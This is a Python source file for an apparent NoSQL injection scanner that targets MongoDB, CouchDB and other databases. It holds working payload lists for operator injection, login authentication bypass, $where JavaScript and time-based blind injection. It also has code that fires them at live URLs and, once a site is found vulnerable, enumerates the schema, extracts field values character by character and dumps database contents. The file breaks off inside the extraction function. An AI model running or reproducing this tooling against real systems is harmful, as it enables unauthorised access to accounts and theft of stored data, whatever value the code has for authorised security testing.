"""
NoSQL Injection Scanner v2.0 — MongoDB, CouchDB, Redis Injection Detection

v2.0 upgrades:
  ▸ Schema enumeration via blind $regex (field-name brute + value extraction)
  ▸ Multi-DB dump: Elasticsearch _search, Redis KEYS/CONFIG GET, Cassandra system_schema
  ▸ Severity classification: critical/high/medium/low on every finding

v1.0 features:
1. MongoDB operator injection ($gt, $ne, $regex, $where, $exists)
2. JSON body injection (replace string values with operator objects)
3. Authentication bypass testing
4. Boolean-based blind NoSQL via $regex timing
5. JavaScript injection via $where operator
6. URL-encoded operator injection for GET params
7. Array injection for parameter pollution
8. Error-based detection (leaked error messages)

Supports: MongoDB, CouchDB, Redis (via SSRF), Cassandra, Elasticsearch
Integrates with: WAFDetector, SQLiScanner (shared param extraction)
"""

import re
import asyncio
import aiohttp
import json
import random
import time
import hashlib
from typing import Dict, List, Optional, Tuple, Set, Any
from dataclasses import dataclass, field
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse, urljoin, quote
from loguru import logger

try:
    from bs4 import BeautifulSoup
except ImportError:
    BeautifulSoup = None
    logger.warning("[NoSQL] bs4 not installed — auth bypass login-form detection disabled")


# ──────────────────────────────────────────────────────────────────
# Data classes
# ──────────────────────────────────────────────────────────────────

@dataclass
class NoSQLResult:
    """Result of NoSQL injection testing."""
    url: str
    parameter: str
    vulnerable: bool = False
    nosql_type: str = ""          # operator, auth_bypass, js_injection, boolean_blind, error
    dbms: str = ""                # mongodb, couchdb, redis
    payload_used: str = ""
    evidence: str = ""
    data_leaked: str = ""         # Any data extracted
    confidence: float = 0.0
    injection_point: str = "url"  # url, json_body, post_form, header
    severity: str = "high"


# ──────────────────────────────────────────────────────────────────
# Detection heuristics — Check if target might use NoSQL
# ──────────────────────────────────────────────────────────────────

NOSQL_TECH_INDICATORS = [
    # Response headers
    re.compile(r'x-powered-by:\s*(express|node|koa|hapi|meteor|mean)', re.I),
    re.compile(r'server:\s*(mongoose|mongo)', re.I),
    # Body content
    re.compile(r'ObjectId\s*\(\s*["\'][0-9a-f]{24}["\']\s*\)', re.I),  # MongoDB ObjectId
    re.compile(r'"_id"\s*:\s*\{?\s*"\$oid"', re.I),                     # BSON $oid
    re.compile(r'MongoError|MongoClient|mongoose\.Schema', re.I),
    re.compile(r'CouchDB|couchdb|cloudant', re.I),
]

# Error signatures
NOSQL_ERROR_PATTERNS = {
    "mongodb": [
        re.compile(r'MongoError', re.I),
        re.compile(r'MongoServerError', re.I),
        re.compile(r'SyntaxError:.*JSON', re.I),
        re.compile(r'Mongo\.Collection', re.I),
        re.compile(r'\$where|BadValue.*\$where', re.I),
        re.compile(r'MongoDB.*exception', re.I),
        re.compile(r'ns not found', re.I),
        re.compile(r'can\'t canonicalize query', re.I),
        re.compile(r'\$[a-z]+.*operator', re.I),
        re.compile(r'BSONObj size:.*invalid', re.I),
        re.compile(r'assertion.*src/mongo', re.I),
    ],
    "couchdb": [
        re.compile(r'error.*couchdb', re.I),
        re.compile(r'"error"\s*:\s*"not_found"', re.I),
        re.compile(r'_design/.*_view/', re.I),
        re.compile(r'org\.apache\.couchdb', re.I),
    ],
    "redis": [
        re.compile(r'WRONGTYPE Operation', re.I),
        re.compile(r'ERR.*redis', re.I),
        re.compile(r'Redis\.Cluster', re.I),
    ],
}


# ──────────────────────────────────────────────────────────────────
# Payload databases
# ──────────────────────────────────────────────────────────────────

# ── URL parameter injection (GET encoding) ──
# These convert param=value to param[$ne]=value (MongoDB operator injection via PHP/Express parsing)
URL_OPERATOR_PAYLOADS = [
    # Basic operator injection
    ("[$ne]", "1"),                     # Not equal — bypasses equality checks
    ("[$gt]", ""),                      # Greater than empty string — matches everything
    ("[$gte]", ""),                     # Greater than or equal
    ("[$lt]", "zzzzz"),                 # Less than — matches most strings
    ("[$exists]", "true"),              # Field exists
    ("[$regex]", ".*"),                 # Regex match everything
    ("[$regex]", "^a"),                 # Regex starts with 'a'
    ("[$in][]", "admin"),              # Array $in operator
    ("[$nin][]", "impossible_value"),   # Not in array
]

# ── Authentication bypass payloads ──
AUTH_BYPASS_JSON = [
    # Classic auth bypass — username/password as operators
    {"username": {"$ne": ""}, "password": {"$ne": ""}},
    {"username": {"$gt": ""}, "password": {"$gt": ""}},
    {"username": {"$exists": True}, "password": {"$exists": True}},
    {"username": {"$regex": ".*"}, "password": {"$regex": ".*"}},
    {"username": {"$ne": "nonexistent"}, "password": {"$ne": "nonexistent"}},
    # Admin-targeted
    {"username": "admin", "password": {"$ne": ""}},
    {"username": "admin", "password": {"$gt": ""}},
    {"username": {"$regex": "^admin"}, "password": {"$ne": ""}},
    # Email-based
    {"email": {"$ne": ""}, "password": {"$ne": ""}},
    {"email": {"$gt": ""}, "password": {"$gt": ""}},
    {"email": {"$regex": ".*@.*"}, "password": {"$ne": ""}},
]

# URL-encoded auth bypass (for traditional form POST)
AUTH_BYPASS_URL = [
    {"username[$ne]": "", "password[$ne]": ""},
    {"username[$gt]": "", "password[$gt]": ""},
    {"username[$regex]": ".*", "password[$regex]": ".*"},
    {"username": "admin", "password[$ne]": ""},
    {"email[$ne]": "", "password[$ne]": ""},
    {"username[$exists]": "true", "password[$exists]": "true"},
]

# ── JavaScript injection via $where ──
JS_INJECTION_PAYLOADS = [
    "1; return true",
    "1; return true;//",
    "'; return true; var a='",
    "1 || true",
    "this.password.match(/.*/)",
    "function(){return true}",
    "1;sleep(5000)",                    # Time-based blind
]

# ── JSON body operator injection ──
# For APIs that accept JSON bodies {"param": "value"} → {"param": {"$ne": ""}}
JSON_OPERATOR_PAYLOADS = [
    {"$ne": ""},
    {"$gt": ""},
    {"$ne": 1},
    {"$gt": -1},
    {"$regex": ".*"},
    {"$exists": True},
    {"$in": ["admin", "root", "test"]},
    {"$where": "1"},
    {"$or": [{"x": 1}]},
]

# ── Advanced MongoDB injection ($lookup / $function / $accumulator) ──
ADVANCED_MONGO_PAYLOADS = [
    # $lookup — can read other collections (MongoDB 3.6+)
    {"$lookup": {"from": "users", "localField": "_id", "foreignField": "_id", "as": "leaked"}},
    # $function — server-side JS execution (MongoDB 4.4+)
    {"$function": {"body": "function(){return true}", "args": [], "lang": "js"}},
    # $accumulator — server-side JS in aggregation
    {"$accumulator": {"init": "function(){return 0}", "accumulate": "function(s,v){return s+1}",
                      "accumulateArgs": ["$_id"], "merge": "function(a,b){return a+b}", "lang": "js"}},
    # $expr with $regexMatch
    {"$expr": {"$regexMatch": {"input": "$password", "regex": ".*"}}},
]

# ── CouchDB Mango query injection ──
COUCHDB_MANGO_PAYLOADS = [
    {"selector": {"_id": {"$gt": None}}, "limit": 5},
    {"selector": {"password": {"$regex": ".*"}}, "fields": ["_id", "username", "password"]},
    {"selector": {"$or": [{"type": "user"}, {"role": "admin"}]}},
]


# ──────────────────────────────────────────────────────────────────
# NoSQL Scanner
# ──────────────────────────────────────────────────────────────────

class NoSQLScanner:
    """NoSQL injection detection engine — MongoDB, CouchDB, Redis."""

    def __init__(self, config=None):
        self.config = config
        self.timeout = 15
        self.max_params = 8
        self._semaphore = asyncio.Semaphore(3)

    # ──────────────────────────────────────────────────────────
    # Main entry point
    # ──────────────────────────────────────────────────────────

    async def scan(
        self,
        url: str,
        session: aiohttp.ClientSession,
        waf_name: Optional[str] = None,
        html_body: str = None,
    ) -> List[NoSQLResult]:
        """
        Full NoSQL injection scan.
        
        1. Check if target likely uses NoSQL (tech indicators)
        2. URL parameter operator injection ($ne, $gt, $regex)
        3. JSON body operator injection (if API endpoint)
        4. Authentication bypass testing (if login form found)
        5. JavaScript $where injection
        6. Error-based detection
        
        Args:
            url: Target URL
            session: aiohttp session
            waf_name: Detected WAF name
            html_body: Pre-fetched HTML (optional)
            
        Returns:
            List of NoSQLResult
        """
        results = []

        # Step 0: Fetch page if not provided
        if not html_body:
            try:
                async with session.get(url, ssl=False,
                                      timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                    html_body = await resp.text(errors='replace')
                    headers = dict(resp.headers)
            except Exception as e:
                logger.debug(f"[NoSQL] Failed to fetch {url}: {e}")
                return results
        else:
            headers = {}

        # Step 1: Tech detection — is NoSQL likely?
        is_nosql_likely = self._detect_nosql_tech(html_body, headers)
        detected_db = self._detect_db_type(html_body, headers)

        # FIX: Check for SQL error signatures — if present, this is likely a SQL-backed
        # site that returned varied content, NOT a NoSQL injection.
        _SQL_ERROR_SIGS = [
            r'(?:SQL\s*syntax|mysql_|ORA-\d|PLS-\d|SQLSTATE|pg_query|sqlite3?_)',
            r'(?:Microsoft.*ODBC|\[ODBC\]|80040e14|SqlClient)',
            r'(?:You have an error in your SQL)',
        ]
        _has_sql_errors = any(
            re.search(sig, html_body, re.I) for sig in _SQL_ERROR_SIGS
        )

        # Step 2: URL parameter injection
        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)
        if params and (is_nosql_likely or not _has_sql_errors):
            url_results = await self._test_url_params(url, params, session, detected_db)
            results.extend(url_results)

        # Step 3: JSON body injection (for API-like endpoints)
        if self._is_api_endpoint(url, html_body, headers) and (is_nosql_likely or not _has_sql_errors):
            json_results = await self._test_json_body(url, params, session, detected_db)
            results.extend(json_results)

        # Step 4: Auth bypass (if login form detected)
        if self._has_login_form(html_body) and is_nosql_likely:
            auth_results = await self._test_auth_bypass(url, html_body, session)
            results.extend(auth_results)

        # Step 5: Error-based detection from initial responses
        error_db = self._check_errors(html_body)
        if error_db and not results:
            results.append(NoSQLResult(
                url=url,
                parameter="(error-based)",
                vulnerable=True,
                nosql_type="error",
                dbms=error_db,
                evidence=f"NoSQL error signature detected: {error_db}",
                confidence=0.6,
                severity="medium",
            ))

        # Step 6: Redis CRLF command injection (via SSRF or direct params)
        redis_results = await self._test_redis_injection(url, params, session)
        results.extend(redis_results)

        # Step 7: Elasticsearch query injection
        es_results = await self._test_elasticsearch_injection(url, params, session, html_body, headers)
        results.extend(es_results)

        # Step 8: Cassandra CQL injection
        cql_results = await self._test_cassandra_cql(url, params, session, html_body, headers)
        results.extend(cql_results)

        # ── v2.0: Classify severity on every finding ──
        for r in results:
            self.classify_severity(r)

        # ── v2.0: Schema enumeration (blind $regex) on first confirmed blind param ──
        for r in results:
            if r.vulnerable and r.nosql_type in ("operator", "boolean_blind") and r.injection_point == "url":
                try:
                    schema = await self.enumerate_schema_blind(url, r.parameter, session, max_fields=15)
                    if schema:
                        r.data_leaked = json.dumps(schema, indent=2)[:2000]
                        r.severity = "critical"
                        logger.info(f"[NoSQL] Schema enum found {len(schema)} fields on {url[:60]}")
                except Exception as e:
                    logger.debug(f"[NoSQL] Schema enum error: {e}")
                break  # Only enumerate once per URL

        # ── v2.0: Multi-DB dump on confirmed targets ──
        if results:
            confirmed_db = next((r.dbms for r in results if r.vulnerable), "")
            if confirmed_db in ("elasticsearch", "redis", "cassandra"):
                try:
                    dump_results = await self.multi_db_dump(url, session, confirmed_db)
                    results.extend(dump_results)
                except Exception as e:
                    logger.debug(f"[NoSQL] Multi-DB dump error: {e}")

        if results:
            logger.info(f"[NoSQL] Found {len(results)} NoSQL injection issues on {url[:60]}")

        return results

    # ──────────────────────────────────────────────────────────
    # Tech detection
    # ──────────────────────────────────────────────────────────

    def _detect_nosql_tech(self, body: str, headers: Dict) -> bool:
        """Check if the target likely uses a NoSQL database."""
        header_str = '\n'.join(f"{k}: {v}" for k, v in headers.items()) if headers else ""
        combined = header_str + '\n' + body

        for pattern in NOSQL_TECH_INDICATORS:
            if pattern.search(combined):
                return True

        # Check for common NoSQL-backed frameworks
        frameworks = ['express', 'meteor', 'mean', 'mern', 'koa', 'hapi', 'next.js', 'nuxt']
        for fw in frameworks:
            if fw.lower() in combined.lower():
                return True

        return False

    def _detect_db_type(self, body: str, headers: Dict) -> str:
        """Try to identify the specific NoSQL database."""
        combined = str(headers) + '\n' + body if headers else body

        for db, patterns in NOSQL_ERROR_PATTERNS.items():
            for pat in patterns:
                if pat.search(combined):
                    return db

        # Heuristic: ObjectId → MongoDB (require contextual clues, not just hex pattern)
        # 24-char hex alone has too many false positives (git hashes, UUIDs, etc.)
        if re.search(r'\b[0-9a-f]{24}\b', body) and not re.search(r'[0-9a-f]{32}', body):
            # Require additional MongoDB context to confirm
            mongo_context = re.search(r'(?:_id|ObjectId|mongo|bson|document|collection)', body, re.I)
            if mongo_context:
                return "mongodb"

        return ""

    def _is_api_endpoint(self, url: str, body: str, headers: Dict) -> bool:
        """Check if URL is likely a JSON API endpoint."""
        # URL patterns
        if '/api/' in url or '/v1/' in url or '/v2/' in url or '/graphql' in url:
            return True
        # Content-Type hints
        ct = str(headers.get('Content-Type', headers.get('content-type', '')))
        if 'application/json' in ct:
            return True
        # Body looks like JSON
        body_stripped = body.strip()
        if body_stripped.startswith('{') or body_stripped.startswith('['):
            return True
        return False

    def _has_login_form(self, body: str) -> bool:
        """Check if page contains a login form."""
        login_indicators = [
            re.compile(r'<form[^>]*(?:login|signin|auth|account)', re.I),
            re.compile(r'<input[^>]*name=["\'](?:username|email|user|login)', re.I),
            re.compile(r'<input[^>]*type=["\']password["\']', re.I),
            re.compile(r'(?:log\s*in|sign\s*in|authenticate)', re.I),
        ]
        matches = sum(1 for p in login_indicators if p.search(body))
        return matches >= 2  # At least 2 indicators

    def _check_errors(self, body: str) -> str:
        """Check for NoSQL error messages in response."""
        for db, patterns in NOSQL_ERROR_PATTERNS.items():
            for pat in patterns:
                if pat.search(body):
                    return db
        return ""

    # ──────────────────────────────────────────────────────────
    # URL parameter operator injection
    # ──────────────────────────────────────────────────────────

    async def _test_url_params(
        self, url: str, params: Dict, session: aiohttp.ClientSession,
        detected_db: str = "",
    ) -> List[NoSQLResult]:
        """Test URL parameters with NoSQL operator injection."""
        results = []
        parsed = urlparse(url)
        param_names = list(params.keys())[:self.max_params]

        # Get baseline response
        try:
            async with session.get(url, ssl=False,
                                  timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                baseline_body = await resp.text(errors='replace')
                baseline_status = resp.status
                baseline_len = len(baseline_body)
        except Exception as e:
            logger.debug(f"NoSQL/proxy exception: {e}")
            return results

        for pname in param_names:
            async with self._semaphore:
                for operator_suffix, operator_value in URL_OPERATOR_PAYLOADS:
                    try:
                        # Build injected URL: param[$ne]=value
                        new_params = {}
                        for k, v in params.items():
                            if k == pname:
                                new_params[k + operator_suffix] = operator_value
                            else:
                                new_params[k] = v[0] if isinstance(v, list) else v

                        new_query = urlencode(new_params, doseq=False)
                        test_url = urlunparse((parsed.scheme, parsed.netloc, parsed.path,
                                              parsed.params, new_query, parsed.fragment))

                        async with session.get(test_url, ssl=False,
                                              timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                            body = await resp.text(errors='replace')
                            status = resp.status

                        # Detect successful injection
                        vuln_detected = False
                        evidence = ""
                        confidence = 0.0

                        # Check for NoSQL errors (triggered by invalid operator)
                        error_db = self._check_errors(body)
                        if error_db:
                            vuln_detected = True
                            evidence = f"NoSQL error triggered with {operator_suffix}: {error_db}"
                            confidence = 0.75
                            detected_db = error_db

                        # Check for significant response difference
                        # $ne="" should return different results than normal query
                        elif operator_suffix == "[$ne]":
                            body_diff = abs(len(body) - baseline_len)
                            # FIX: Raised threshold from 500→2000 bytes AND require >20% change
                            pct_change = body_diff / max(baseline_len, 1)
                            if body_diff > 2000 and pct_change > 0.20 and status == 200:
                                # Different content returned — operator was processed
                                vuln_detected = True
                                evidence = (f"Response diff with {operator_suffix}: "
                                          f"baseline={baseline_len}, injected={len(body)} "
                                          f"(diff={body_diff}, {pct_change:.0%})")
                                confidence = 0.65

                        # $regex=.* returning more data than normal
                        elif operator_suffix == "[$regex]" and operator_value == ".*":
                            if len(body) > baseline_len * 1.5 and status == 200:
                                vuln_detected = True
                                evidence = f"$regex wildcard returned more data: {len(body)} vs {baseline_len}"
                                confidence = 0.7

                        if vuln_detected:
                            results.append(NoSQLResult(
                                url=url,
                                parameter=pname,
                                vulnerable=True,
                                nosql_type="operator",
                                dbms=detected_db or "unknown",
                                payload_used=f"{pname}{operator_suffix}={operator_value}",
                                evidence=evidence,
                                confidence=confidence,
                                injection_point="url",
                            ))
                            break  # Found vuln, move to next param

                        await asyncio.sleep(random.uniform(0.1, 0.2))

                    except Exception as e:
                        logger.debug(f"[NoSQL] URL param test error: {e}")

        return results

    # ──────────────────────────────────────────────────────────
    # JSON body injection
    # ──────────────────────────────────────────────────────────

    async def _test_json_body(
        self, url: str, params: Dict, session: aiohttp.ClientSession,
        detected_db: str = "",
    ) -> List[NoSQLResult]:
        """Test JSON body injection for API endpoints."""
        results = []

        # Build a base JSON body from URL params or common fields
        if params:
            base_body = {k: v[0] if isinstance(v, list) else v for k, v in params.items()}
        else:
            base_body = {"id": "1", "query": "test"}

        # Get baseline
        try:
            async with session.post(url, json=base_body, ssl=False,
                                   timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                baseline_body = await resp.text(errors='replace')
                baseline_status = resp.status
                baseline_len = len(baseline_body)
        except Exception:
            return results

        # Test each parameter with operator payloads
        for pname in list(base_body.keys())[:self.max_params]:
            for operator_payload in JSON_OPERATOR_PAYLOADS[:5]:
                try:
                    test_body = dict(base_body)
                    test_body[pname] = operator_payload

                    async with session.post(url, json=test_body, ssl=False,
                                           timeout=aiohttp.ClientTimeout(total=self.timeout),
                                           headers={"Content-Type": "application/json"}) as resp:
                        body = await resp.text(errors='replace')
                        status = resp.status

                    # Check for indication of injection
                    error_db = self._check_errors(body)
                    body_diff = abs(len(body) - baseline_len)

                    if error_db:
                        results.append(NoSQLResult(
                            url=url,
                            parameter=pname,
                            vulnerable=True,
                            nosql_type="operator",
                            dbms=error_db,
                            payload_used=json.dumps({pname: operator_payload}),
                            evidence=f"JSON operator injection triggered {error_db} error",
                            confidence=0.8,
                            injection_point="json_body",
                        ))
                        break

                    # Response changed significantly → operator was processed
                    # v9.5: Raised threshold from 500→2000 bytes + require >30% change
                    # to avoid false positives from dynamic page content (ads, CSRF tokens, etc.)
                    _baseline_len = max(baseline_len, 1)
                    _pct_diff = body_diff / _baseline_len
                    if body_diff > 2000 and _pct_diff > 0.3 and status == 200 and status == baseline_status:
                        results.append(NoSQLResult(
                            url=url,
                            parameter=pname,
                            vulnerable=True,
                            nosql_type="operator",
                            dbms=detected_db or "unknown",
                            payload_used=json.dumps({pname: operator_payload}),
                            evidence=f"JSON body response diff: {body_diff} bytes ({_pct_diff:.0%})",
                            confidence=0.55,
                            injection_point="json_body",
                        ))
                        break

                except Exception as e:
                    logger.debug(f"[NoSQL] JSON body test error: {e}")

        # Test $where JavaScript injection
        for pname in list(base_body.keys())[:3]:
            for js_payload in JS_INJECTION_PAYLOADS[:3]:
                try:
                    test_body = dict(base_body)
                    test_body["$where"] = js_payload

                    async with session.post(url, json=test_body, ssl=False,
                                           timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                        body = await resp.text(errors='replace')
                        status = resp.status

                    if status == 200 and abs(len(body) - baseline_len) > 100:
                        results.append(NoSQLResult(
                            url=url,
                            parameter="$where",
                            vulnerable=True,
                            nosql_type="js_injection",
                            dbms="mongodb",
                            payload_used=json.dumps({"$where": js_payload}),
                            evidence=f"$where JS injection changed response",
                            confidence=0.75,
                            injection_point="json_body",
                            severity="critical",
                        ))
                        break

                except Exception as e:
                    logger.debug(f"NoSQL/proxy exception: {e}")
                    continue

        # Test advanced MongoDB payloads ($lookup, $function, $accumulator)
        for adv_payload in ADVANCED_MONGO_PAYLOADS:
            try:
                test_body = dict(base_body)
                test_body.update(adv_payload)
                async with session.post(url, json=test_body, ssl=False,
                                       timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                    body = await resp.text(errors='replace')
                    status = resp.status

                error_db = self._check_errors(body)
                key = list(adv_payload.keys())[0]
                # Error = the server tried to parse the operator (confirms MongoDB)
                if error_db:
                    results.append(NoSQLResult(
                        url=url, parameter=key, vulnerable=True,
                        nosql_type="operator", dbms=error_db,
                        payload_used=json.dumps(adv_payload),
                        evidence=f"Advanced {key} triggered {error_db} error",
                        confidence=0.75, injection_point="json_body",
                    ))
                    break
                # Significant response change = operator may have been executed
                if abs(len(body) - baseline_len) > 500 and status == 200:
                    results.append(NoSQLResult(
                        url=url, parameter=key, vulnerable=True,
                        nosql_type="operator", dbms="mongodb",
                        payload_used=json.dumps(adv_payload),
                        evidence=f"Advanced {key} changed response by {abs(len(body) - baseline_len)}b",
                        confidence=0.65, injection_point="json_body", severity="critical",
                    ))
                    break
            except Exception as _exc:
                logger.debug(f"Suppressed Exception: {_exc}")
                continue

        # Test CouchDB Mango injection (if CouchDB detected or /_find endpoint exists)
        if detected_db == "couchdb" or '/_find' in url or '/couchdb' in url.lower():
            mango_results = await self._test_couchdb_mango(url, session)
            results.extend(mango_results)

        # Test time-based blind via $where sleep()
        time_result = await self._test_time_blind(url, base_body, session)
        if time_result:
            results.append(time_result)

        return results

    # ──────────────────────────────────────────────────────────
    # Authentication bypass
    # ──────────────────────────────────────────────────────────

    async def _test_auth_bypass(
        self, url: str, html_body: str, session: aiohttp.ClientSession,
    ) -> List[NoSQLResult]:
        """Test login forms for NoSQL authentication bypass."""
        results = []

        # Extract form action
        if BeautifulSoup is None:
            logger.debug("[NoSQL] bs4 not available, skipping auth bypass")
            return results
        try:
            soup = BeautifulSoup(html_body, 'html.parser')
        except Exception as e:
            logger.debug(f"NoSQL/proxy exception: {e}")
            return results

        # Find login forms
        forms = soup.find_all('form')
        login_form = None
        for form in forms:
            inputs = form.find_all('input')
            has_password = any(
                i.get('type', '').lower() == 'password' for i in inputs
            )
            if has_password:
                login_form = form
                break

        if not login_form:
            return results

        action = login_form.get('action', '')
        method = login_form.get('method', 'post').lower()

        # Resolve form action to full URL
        if action:
            from urllib.parse import urljoin
            action_url = urljoin(url, action)
        else:
            action_url = url  # POST to same page if no action specified

        # Determine content type
        enctype = login_form.get('enctype', 'application/x-www-form-urlencoded')
        is_json = 'json' in enctype.lower() or self._is_api_endpoint(url, html_body, {})

        # Get baseline (normal failed login)
        normal_data = {"username": "admin", "password": "wrong_password_12345"}
        try:
            if is_json:
                async with session.post(action_url, json=normal_data, ssl=False,
                                       timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                    baseline = await resp.text(errors='replace')
                    baseline_status = resp.status
            else:
                async with session.post(action_url, data=normal_data, ssl=False,
                                       timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                    baseline = await resp.text(errors='replace')
                    baseline_status = resp.status
        except Exception as e:
            logger.debug(f"NoSQL/proxy exception: {e}")
            return results

        # Test auth bypass payloads
        payloads = AUTH_BYPASS_JSON if is_json else AUTH_BYPASS_URL

        for payload in payloads[:5]:
            try:
                if is_json:
                    async with session.post(action_url, json=payload, ssl=False,
                                           timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                        body = await resp.text(errors='replace')
                        status = resp.status
                else:
                    async with session.post(action_url, data=payload, ssl=False,
                                           timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                        body = await resp.text(errors='replace')
                        status = resp.status

                # Detect successful bypass
                bypass_detected = False
                evidence = ""

                # Check for NoSQL error
                error_db = self._check_errors(body)
                if error_db:
                    bypass_detected = True
                    evidence = f"Auth bypass triggered {error_db} error"

                # Check for redirect to dashboard/profile/home (bypass success)
                if status in (301, 302, 303, 307):
                    location = str(resp.headers.get('Location', ''))
                    if any(x in location.lower() for x in ['dashboard', 'home', 'profile', 'admin', 'welcome']):
                        bypass_detected = True
                        evidence = f"Auth bypass redirected to: {location}"

                # Check for significant response difference
                # v9.5: Raised threshold 500→1000 to reduce FPs from dynamic content
                if abs(len(body) - len(baseline)) > 1000 and status == 200:
                    # Check for success indicators
                    success_words = ['welcome', 'dashboard', 'logout', 'profile', 'settings', 'account']
                    if any(w in body.lower() for w in success_words):
                        bypass_detected = True
                        evidence = f"Auth bypass: response contains success indicators"

                if bypass_detected:
                    results.append(NoSQLResult(
                        url=action_url,
                        parameter="login",
                        vulnerable=True,
                        nosql_type="auth_bypass",
                        dbms="mongodb",
                        payload_used=json.dumps(payload) if is_json else str(payload),
                        evidence=evidence,
                        confidence=0.85,
                        injection_point="json_body" if is_json else "post_form",
                        severity="critical",
                    ))
                    break  # One bypass is enough

                await asyncio.sleep(random.uniform(0.3, 0.5))

            except Exception as e:
                logger.debug(f"[NoSQL] Auth bypass test error: {e}")

        return results

    # ──────────────────────────────────────────────────────────
    # CouchDB Mango query injection
    # ──────────────────────────────────────────────────────────

    async def _test_couchdb_mango(
        self, url: str, session: aiohttp.ClientSession,
    ) -> List[NoSQLResult]:
        """Test CouchDB /_find Mango query injection."""
        results = []
        parsed = urlparse(url)
        # Try /_find endpoint at current path and root
        find_urls = []
        if '/_find' in url:
            find_urls.append(url)
        else:
            base = f"{parsed.scheme}://{parsed.netloc}"
            find_urls.append(f"{base}/_find")
            # Try with current path prefix (e.g. /dbname/_find)
            path_parts = parsed.path.strip('/').split('/')
            if path_parts and path_parts[0]:
                find_urls.append(f"{base}/{path_parts[0]}/_find")

        for find_url in find_urls:
            for payload in COUCHDB_MANGO_PAYLOADS:
                try:
                    async with session.post(find_url, json=payload, ssl=False,
                                           timeout=aiohttp.ClientTimeout(total=self.timeout),
                                           headers={"Content-Type": "application/json"}) as resp:
                        body = await resp.text(errors='replace')
                        status = resp.status

                    if status == 200 and ('"docs"' in body or '"rows"' in body):
                        results.append(NoSQLResult(
                            url=find_url, parameter="_find",
                            vulnerable=True, nosql_type="operator",
                            dbms="couchdb",
                            payload_used=json.dumps(payload),
                            evidence=f"CouchDB Mango query returned docs at {find_url}",
                            confidence=0.85, injection_point="json_body",
                            severity="critical",
                        ))
                        return results  # One confirmation is enough
                except Exception as _exc:
                    logger.debug(f"Suppressed Exception: {_exc}")
                    continue
        return results

    # ──────────────────────────────────────────────────────────
    # Time-based blind via $where sleep()
    # ──────────────────────────────────────────────────────────

    async def _test_time_blind(
        self, url: str, base_body: Dict, session: aiohttp.ClientSession,
    ) -> Optional[NoSQLResult]:
        """Time-based blind NoSQL injection via $where sleep()."""
        sleep_ms = 3000
        threshold = sleep_ms / 1000.0 * 0.8  # 80% of sleep time

        # Fast baseline timing
        try:
            t0 = time.monotonic()
            async with session.post(url, json=base_body, ssl=False,
                                   timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                await resp.text(errors='replace')
            baseline_time = time.monotonic() - t0
        except Exception:
            return None

        # Test with sleep payload
        sleep_body = dict(base_body)
        sleep_body["$where"] = f"sleep({sleep_ms})"
        try:
            t0 = time.monotonic()
            async with session.post(url, json=sleep_body, ssl=False,
                                   timeout=aiohttp.ClientTimeout(total=max(self.timeout, 10))) as resp:
                await resp.text(errors='replace')
            elapsed = time.monotonic() - t0
        except asyncio.TimeoutError:
            # Timeout can also indicate sleep worked
            elapsed = self.timeout
        except Exception:
            return None

        time_diff = elapsed - baseline_time
        if time_diff >= threshold:
            return NoSQLResult(
                url=url, parameter="$where",
                vulnerable=True, nosql_type="time_blind",
                dbms="mongodb",
                payload_used=json.dumps({"$where": f"sleep({sleep_ms})"}),
                evidence=f"Time-based blind: baseline={baseline_time:.1f}s, sleep={elapsed:.1f}s (diff={time_diff:.1f}s)",
                confidence=0.8, injection_point="json_body",
                severity="critical",
            )
        return None

    # ──────────────────────────────────────────────────────────
    # Boolean-based blind NoSQL
    # ──────────────────────────────────────────────────────────

    async def scan_blind(
        self, url: str, param: str, session: aiohttp.ClientSession,
    ) -> Optional[NoSQLResult]:
        """Boolean-based blind NoSQL injection via $regex."""
        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)

        if param not in params:
            return None

        # Baseline: true condition
        try:
            true_params = {k: (v[0] if isinstance(v, list) else v) for k, v in params.items()}
            true_params[f"{param}[$regex]"] = ".*"
            if param in true_params:
                del true_params[param]
            true_url = urlunparse((parsed.scheme, parsed.netloc, parsed.path,
                                  parsed.params, urlencode(true_params), parsed.fragment))

            async with session.get(true_url, ssl=False,
                                  timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                true_body = await resp.text(errors='replace')
                true_len = len(true_body)
        except Exception as e:
            logger.debug(f"NoSQL/proxy exception: {e}")
            return None

        # False condition
        try:
            false_params = {k: (v[0] if isinstance(v, list) else v) for k, v in params.items()}
            false_params[f"{param}[$regex]"] = "^impossible_value_xyz_99999$"
            if param in false_params:
                del false_params[param]
            false_url = urlunparse((parsed.scheme, parsed.netloc, parsed.path,
                                   parsed.params, urlencode(false_params), parsed.fragment))

            async with session.get(false_url, ssl=False,
                                  timeout=aiohttp.ClientTimeout(total=self.timeout)) as resp:
                false_body = await resp.text(errors='replace')
                false_len = len(false_body)
        except Exception as e:
            logger.debug(f"NoSQL/proxy exception: {e}")
            return None

        # If true and false responses differ significantly → blind NoSQL
        diff = abs(true_len - false_len)
        if diff > 100:
            return NoSQLResult(
                url=url,
                parameter=param,
                vulnerable=True,
                nosql_type="boolean_blind",
                dbms="mongodb",
                payload_used=f"{param}[$regex]=.*",
                evidence=f"Boolean blind: true={true_len}, false={false_len} (diff={diff})",
                confidence=0.7,
                injection_point="url",
                severity="high",
            )

        return None

    # ──────────────────────────────────────────────────────────
    # Data extraction (via blind $regex)
    # ──────────────────────────────────────────────────────────

    async def extract_field_blind(
        self, url: str, param: str, session: aiohttp.ClientSession,
        charset: str = "abcdefghijklmnopqrstuvwxyz0123456789",
        max_length: int = 32,
        field_name: str = "",
    ) -> str:
        """Extract a field value character by character using $regex blind.
        
        Args:
            param: The vulnerable HTTP parameter (used as injection point).
            field_name: The MongoDB document field to extract. If empty,
                        defaults to ``param`` (original behaviour).
        """
        # When a specific field_name is given we inject $regex on that field
        # while keeping the main param satisfied with $ne (always-true).
        target = field_name or param
        parsed = urlparse(url)
